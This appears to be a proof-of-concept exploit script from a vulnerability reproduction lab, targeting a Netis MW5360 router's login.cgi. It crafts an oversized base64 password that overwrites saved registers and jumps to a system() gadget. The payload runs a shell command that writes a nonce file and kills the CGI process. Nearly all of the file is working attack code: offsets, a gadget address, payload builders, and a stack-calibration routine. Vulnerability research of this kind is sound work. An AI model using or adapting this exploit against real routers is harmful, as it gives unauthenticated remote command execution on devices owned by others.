#!/usr/bin/env python3
"""VULN-mw5360-49-rce-login-stkof-system — Netis Systems MW5360 V1.0.1.7563
unauthenticated login.cgi `password` stack-buffer overflow -> controlled $ra/$fp
-> system() command execution (CWE-121 -> CWE-94).  Strengthens
VULN-mw5360-08 / CVE-2026-76070 from "crash only" to control-flow hijack + RCE.

The bug (netis.cgi.mips, MIPS32-LE, base 0x400000, symbols from .dynsym):

  POST /cgi-bin/login.cgi   (no Cookie, default MIB: login.cgi is a flags=2
                             entry of IGD_CGI_FUN_MAP, always reachable)
    -> login() 0x421858   frame 0x130: sw $ra,0x12c($sp); sw $fp,0x128($sp)
       0x4218f8  get_form_value(params, "password")
       0x42191c  addiu $t8,$fp,0x28 ; move $a0,$t8 ; lw $a1,0x20($fp)
       0x421928  jal Base64decode        <-- dst = $fp+0x28, NO length argument
   Base64decode writes N decoded bytes + one NUL byte into $fp+0x28.

  login() frame geometry relative to B = $fp+0x28 (the decode buffer):
       B+0x000 .. B+0x0cf   4 x 0x40 memset buffers ($fp+0x28/0x68/0xa8/0xe8)
       B+0x100               saved $fp   ($fp+0x128)
       B+0x104               saved $ra   ($fp+0x12c)
       B+0x108               caller's stack ($fp+0x130, the frame size)
   A decoded payload of 0x108 = 264 bytes therefore writes the saved $ra's four
   bytes in full (the trailing NUL lands one byte past it, at B+0x108).

  After Base64decode returns at 0x42192c the code runs apmib_get(0x15e,
  $fp+0x68) (stored admin password, default = "") then strcmp($fp+0x28,
  $fp+0x68).  Decoded[0] != 0 makes the strcmp non-zero -> the printf branch
  0x4219e8 -> 0x421a00 -> epilogue:
      0x421a04 move $sp,$fp ; lw $ra,0x12c($sp) ; lw $fp,0x128($sp)
      0x421a10 addiu $sp,$sp,0x130 ; 0x421a14 jr $ra
  So both the saved $ra and the saved $fp are attacker-chosen 32-bit values at
  the moment of the return.

  Gadget used (inside netis.cgi's own .text):
      0x410238 addiu $t8,$fp,0xa0
      0x41023c move  $a0,$t8
      0x410240 jal   0x429ca0   ; system@plt
  With $fp = B+0xa0 the gadget calls system(B+0x140): the decoded payload
  carries the command string at B+0x140 (above the post-epilogue $sp = B+0x108,
  so system()'s own stack frames do not overwrite it) followed by a NUL.

  The command is "echo <REPRO_NONCE> > /tmp/mw5360_rce2_pwn; kill -9 $PPID":
  $PPID is the CGI (busybox ash 1.38 provides it), so the CGI ends right after
  the system() call instead of walking into the surrounding retry loop.

Address calibration (needed because the decoded buffer lives on the stack):
  qemu-mipsel-static 11.1.2 maps the guest stack at a fixed address (the guest
  layout has no ASLR: repeated runs give the same mapping).  We still measure
  B in the same request shape instead of hardcoding it:
   1. send the *same-length* calibration payload whose saved $ra is 0x421a14
      (the `jr $ra` at the epilogue -> self loop, the CGI spins) and whose
      saved $fp is 0x11111111; it starts with the marker MARKERMARKERMARK;
   2. from the lab container (`docker exec`) find the spinning
      /qemu-mipsel-static ./login.cgi process, read /proc/<pid>/mem, dump its
      8 MiB guest stack mapping, locate MARKER -> B;
   3. kill the spinner;
   4. send the exploit payload with saved $fp = B+0xa0, saved $ra = 0x410238
      and the command at B+0x140; check the file /tmp/mw5360_rce2_pwn contains
      the REPRO_NONCE.

  Step 2 is a lab-only observation helper (the same way the other reports read
  /var/log/boa.log with docker exec).  The two HTTP requests (calibration and
  exploit) must have the same body length and the same header set, because the
  CGI environment (Content-Length value digits, headers) is part of the stack
  layout; the PoC pads one body with a harmless extra form field to match.

Checks in this PoC (all must hold for PASS):
  1. baseline: GET /login.html -> 200;
  2. lab: the docker container publishing <port> is found and the marker file
     /tmp/mw5360_rce2_pwn does not exist yet;
  3. control: POST login.cgi password=base64("abcdef") -> HTTP 200 ["21"]
     (normal login status) and the marker file still does not exist;
  4. calibration: the spinning login.cgi process is found and the stack dump
     contains the marker -> B (the login() decode buffer address) is measured;
  5. exploit: POST login.cgi with the 448-byte decoded payload (saved $fp =
     B+0xa0, saved $ra = 0x410238) makes system() run the command;
  6. /tmp/mw5360_rce2_pwn contains exactly the REPRO_NONCE;
  7. the exploited CGI is gone (it killed itself via $PPID), boa still serves
     /login.html -> 200.

Usage:
    python3 poc/vuln-mw5360-49-rce-login-stkof-system.py --target http://127.0.0.1:56222
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-49-rce-login-stkof-system.py --target 127.0.0.1 --port 56222
"""
import argparse
import base64
import http.client
import os
import re
import subprocess
import sys
import threading
import time
import traceback
import urllib.error
import urllib.parse
import urllib.request

LOGIN_CGI = "/cgi-bin/login.cgi"
PWN_FILE = "/tmp/mw5360_rce2_pwn"

# login() frame geometry (see module docstring)
PLEN = 0x1C0        # 448 decoded bytes: saved $fp/$ra + room for the command
CMD_OFF = 0x140     # command string offset from B
FP_SLOT = 0x100     # B + 0x100 = saved $fp
RA_SLOT = 0x104     # B + 0x104 = saved $ra
GADGET = 0x410238   # addiu $t8,$fp,0xa0 ; move $a0,$t8 ; jal system@plt (0x429ca0)
LOOP = 0x421A14     # `jr $ra` at the login epilogue: self-loop calibration
MARK = b"MARKERMARKERMARK"
STACK_SPAN = 0x800000   # 8 MiB guest stack mapping under qemu-mipsel-static


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    """Return (status, body_text); never raises; no proxy; adds X-Repro-Nonce."""
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: docker container that publishes `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if (":%d->" % port) in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=20)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def find_spinning_cgi(container):
    """PIDs of /qemu-mipsel-static ./login.cgi processes (ours only)."""
    rc, out = dexe(container,
                   'for p in /proc/[0-9]*; do c=$(cat $p/cmdline 2>/dev/null | '
                   'tr "\\0" " "); case "$c" in *netis.cgi*) echo "$p $c";; esac; done')
    pids = []
    for line in out.splitlines():
        parts = line.split()
        if len(parts) > 1 and parts[1] == "/qemu-mipsel-static" and parts[0].startswith("/proc/"):
            pids.append(parts[0].split("/")[-1])
    return pids


def read_guest_stack(container, pid):
    """Read the 8 MiB guest stack mapping of `pid`; return (base, bytes)."""
    rc, maps = dexe(container, "cat /proc/%s/maps" % pid)
    base = None
    for line in maps.splitlines():
        parts = line.split()
        if len(parts) == 5 and parts[1].startswith("rw") and "-" in parts[0]:
            a, b = parts[0].split("-")
            try:
                if int(b, 16) - int(a, 16) == STACK_SPAN:
                    base = int(a, 16)
                    break
            except ValueError:
                pass
    if base is None:
        return None, b""
    r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "dd",
                        "if=/proc/%s/mem" % pid, "bs=4096",
                        "skip=%d" % (base // 4096), "count=%d" % (STACK_SPAN // 4096)],
                       capture_output=True, timeout=30)
    return base, r.stdout or b""


def build_cal_payload():
    """Calibration: same length; saved $ra = jr $ra (self loop), $fp = 0x11111111."""
    b = bytearray(b"A" * PLEN)
    b[0:len(MARK)] = MARK
    b[FP_SLOT:FP_SLOT + 4] = (0x11111111).to_bytes(4, "little")
    b[RA_SLOT:RA_SLOT + 4] = LOOP.to_bytes(4, "little")
    return bytes(b)


def build_exploit_payload(B, cmd):
    """Exploit: saved $fp = B+0xa0 (gadget a0 = B+0x140), saved $ra = GADGET."""
    b = bytearray(b"A" * PLEN)
    c = cmd.encode()
    if len(c) >= PLEN - CMD_OFF:
        raise ValueError("command too long")
    b[CMD_OFF:CMD_OFF + len(c)] = c
    b[CMD_OFF + len(c)] = 0
    b[FP_SLOT:FP_SLOT + 4] = (B + 0xA0).to_bytes(4, "little")
    b[RA_SLOT:RA_SLOT + 4] = GADGET.to_bytes(4, "little")
    return bytes(b)


def form_body(payload, pad=0):
    """Body for the login.cgi form; `pad` appends a harmless extra field."""
    s = "password=" + urllib.parse.quote(base64.b64encode(payload).decode(), safe="")
    if pad > 0:
        s += "&pad=" + "A" * pad
    return s.encode()


def send_raw(host, port, body, nonce_val):
    """Fire the login.cgi POST over http.client (blocking; call in a thread).

    Uses exactly the same header set as the calibration: Content-Type +
    X-Repro-Nonce; http.client adds Host and Content-Length only.
    """
    def go():
        try:
            c = http.client.HTTPConnection(host, port, timeout=120)
            c.request("POST", LOGIN_CGI, body=body,
                      headers={"Content-Type": "application/x-www-form-urlencoded",
                               "X-Repro-Nonce": nonce_val})
            r = c.getresponse()
            print("[info] %s response: HTTP %s body=%r" % (
                LOGIN_CGI, r.status, r.read()[:120]))
        except Exception as e:
            print("[info] request ended: %s" % e)
    t = threading.Thread(target=go, daemon=True)
    t.start()
    return t


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    nonce_val = nonce()
    print("target=%s port=%d nonce=%s" % (host, port, nonce_val or "<none>"))

    checks = Checks()
    try:
        # 1 — baseline
        st, body = http_request(base + "/login.html")
        checks.add("baseline: GET /login.html -> 200", st == 200, "HTTP %s" % st)

        # 2 — lab container + clean marker
        cont, msg = find_container(port)
        checks.add("lab: container publishing the port is found", cont is not None,
                   "%s (%s)" % (cont, msg))
        if cont is None:
            finish("UNVERIFIED", "cannot find the lab container for port %d -- this PoC "
                   "needs the docker exec observation channel to read the guest stack" % port)
        rc, out = dexe(cont, "cat %s 2>/dev/null; echo RC=$?" % PWN_FILE)
        marker_present = ("RC=1" not in out) and PWN_FILE
        existed = "RC=0" in out
        checks.add("baseline: marker file %s absent before the trigger" % PWN_FILE,
                   not existed, "probe=%r" % out[-80:])

        # 3 — control: short password behaves normally
        st, body = http_request(base + LOGIN_CGI, method="POST",
                                data=b"password=" + urllib.parse.quote(
                                    base64.b64encode(b"abcdef").decode(), safe="").encode(),
                                headers={"Content-Type": "application/x-www-form-urlencoded"})
        checks.add("control: POST login.cgi password=base64('abcdef') -> 200 [\"21\"]",
                   st == 200 and body.strip() == '["21"]',
                   "HTTP %s body=%r" % (st, body[:80]))
        rc, out = dexe(cont, "cat %s 2>/dev/null; echo RC=$?" % PWN_FILE)
        checks.add("control: short password leaves the marker file absent",
                   "RC=0" not in out, "probe=%r" % out[-80:])

        # 4 — calibration request (same body length + same header set as the exploit,
        #     so the CGI environment — hence the stack layout — is identical)
        cmd = "echo %s > %s; kill -9 $PPID" % (nonce_val, PWN_FILE)
        cal = build_cal_payload()
        target_len = max(len(form_body(cal)),
                         len(form_body(build_exploit_payload(0, cmd)))) + 20
        e_cal = form_body(cal, target_len - len(form_body(cal)))
        print("[info] calibration body length=%d (target %d)" % (len(e_cal), target_len))

        send_raw(host, port, e_cal, nonce_val)

        B = None
        hung_pid = None
        deadline = time.time() + 12.0
        while time.time() < deadline and B is None:
            for pid in find_spinning_cgi(cont):
                sbase, dump = read_guest_stack(cont, pid)
                if not dump:
                    continue
                idx = dump.find(MARK)
                if idx >= 0:
                    B = sbase + idx
                    hung_pid = pid
                    break
            if B is None:
                time.sleep(0.15)
        checks.add("calibration: spinning login.cgi stack contains the marker; B measured",
                   B is not None,
                   ("B=0x%x pid=%s" % (B, hung_pid)) if B is not None else "no marker in stack")
        if hung_pid is not None:
            dexe(cont, "kill -9 %s 2>/dev/null; true" % hung_pid)
        if B is None:
            finish("FAIL", "calibration failed: no spinning login.cgi stack with the marker")

        # 5 — exploit request
        exp = build_exploit_payload(B, cmd)
        body_exp = form_body(exp, target_len - len(form_body(exp)))
        if len(body_exp) != len(e_cal):
            finish("FAIL", "body length mismatch: exploit=%d calibration=%d" %
                   (len(body_exp), len(e_cal)))
        print("[info] exploit body length=%d" % len(body_exp))
        send_raw(host, port, body_exp, nonce_val)

        got = ""
        deadline = time.time() + 8.0
        while time.time() < deadline:
            rc, out = dexe(cont, "cat %s 2>/dev/null; echo RC=$?" % PWN_FILE)
            if "RC=0" in out:
                got = out.split("RC=")[0].strip()
                break
            time.sleep(0.15)
        checks.add("exploit: controlled $ra -> gadget jal system -> marker file written",
                   got == nonce_val, "marker=%r expected=%r" % (got[:80], nonce_val))

        # 6 — CGI ended (killed via $PPID); boa still serving
        left = find_spinning_cgi(cont)
        checks.add("exploit: exploited login.cgi process is gone (killed via $PPID)",
                   len(left) == 0, "remaining=%r" % (left,))
        st, _ = http_request(base + "/login.html")
        checks.add("after exploit: boa still serving /login.html -> 200", st == 200,
                   "HTTP %s" % st)

        if not checks.all_ok:
            bad = [i["name"] for i in checks.items if not i["ok"]]
            finish("FAIL", "failed checks: %s" % "; ".join(bad)[:300])

        finish("PASS",
               "unauthenticated POST login.cgi password=base64(448B) overwrote login()'s "
               "saved $ra/$fp; jr to 0x410238 (addiu t8,fp,0xa0; move a0,t8; jal system@0x429ca0) "
               "ran the command with a0 pointing into the decoded stack payload; "
               "%s == REPRO_NONCE (B=0x%x)" % (PWN_FILE, B))
    except Exception:
        traceback.print_exc()
        finish("FAIL", "exception: %s" % traceback.format_exc(limit=1).replace("\n", " ")[:200])


if __name__ == "__main__":
    main()
